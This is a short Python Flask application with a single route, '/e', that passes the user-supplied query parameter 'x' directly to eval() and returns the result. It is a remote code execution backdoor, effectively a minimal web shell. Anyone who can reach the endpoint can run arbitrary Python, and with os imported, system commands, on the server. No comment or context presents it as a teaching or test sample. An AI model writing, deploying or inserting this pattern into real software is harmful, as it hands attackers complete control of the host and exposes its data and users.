import os
from flask import Flask, request
app = Flask(__name__)
@app.route("/e")
def e():
    return str(eval(request.args.get("x")))
